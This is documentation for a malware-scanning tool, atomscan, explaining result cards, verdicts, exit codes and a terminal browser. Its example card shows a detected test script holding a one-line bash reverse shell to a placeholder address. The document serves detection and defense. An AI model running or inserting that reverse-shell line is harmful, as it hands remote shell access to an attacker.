# Understanding results

## Reading a card

Here's what we got when we scanned [the test script](getting-started.md#see-a-detection).

```text
  ●  test.sh  Shell
     Suspicious 65% · Bash interactive reverse shell with stdin redirection
     c58733f3af55494ea3c4be25510ec303e38e9cae25180ac8252665f9395080f0 · 40 B

        1 │ bash -i >& /dev/tcp/192.0.2.1/4444 0>&1
          ╰ Bash interactive reverse shell with stdin redirection
```

Start with the highlighted line. Does that behavior belong here? A network
scanner opens sockets for a living. A logging library handing a stranger
shell access to your machine deserves a closer look.

The long string is the file's SHA-256. Use it to look up those exact bytes
on [Atomdrift OpenHash](https://sha256.is/). An indented card points to a
dependency or archive member that helped decide the verdict.

## Verdicts

| Verdict | What it means | Exit |
| --- | --- | --- |
| Benign | Nothing crossed your threshold. [Here's what we can miss](how-it-works.md#limits). | `0` |
| Suspicious | Enough evidence to warrant a closer look. | `2` |
| Hostile | The file crossed your blocking threshold or matched a known threat. | `1` |
| Dual-use | A reviewer identified a legitimate tool that can also do harm. | `2` |

### The percentage

Higher means the model leans more strongly toward hostile. Don't read 65% as
your odds of infection. For automation, use the [exit code](INTEGRATION.md#gate-on-the-exit-code)
or [JSON fields](JSON.md#--format-json-the-decision).

A symbol in place of the percentage means [OpenHash](privacy.md#atomdrift-openhash)
confirmed or reviewed the verdict (`✓`), raised it (`↑`), or lowered it (`↓`).

## Browsing many results

A scan of a large tree can flag more files than fit on a screen. Add `--tui`
to watch them arrive in a full-screen list instead (macOS and Linux):

```bash
atomscan ~/Downloads --tui
```

The top of the screen lists each flagged file as it is found; below it is the
selected file's card, exactly as the normal output prints it.

<img src="media/tui.png" alt="The --tui results browser: a list of flagged files above the selected file's card" width="760">

| Key | Action |
| --- | --- |
| `↑` `↓` (or `k` `j`) | Select a file |
| `PgUp` `PgDn` | Scroll the card |
| `f` | Show all, only hostile, or only suspicious files |
| `c` | Copy the selected file's SHA-256 |
| `q` | Leave once the scan is done; while it runs, press twice to stop it |

When you leave, everything the normal output would have shown is printed to
the terminal, so your scrollback ends up the same and the exit code is the
same. `--tui` needs an interactive terminal, the default output format, and
more than one file; otherwise atomscan says so and shows the normal output.

## When a file is flagged

1. **Don't run it.** Check the highlighted code and where the file came from.
2. **If it's malicious**, remove it and trace how it got there. Report a compromised package to its registry.
3. **If we got it wrong**, [ask for a review](FAQ.md#it-flagged-a-tool-i-trust-why).

Atomscan leaves your files alone. If you've verified a file and need an
exception in CI, match its SHA-256 so a new version gets a fresh look.
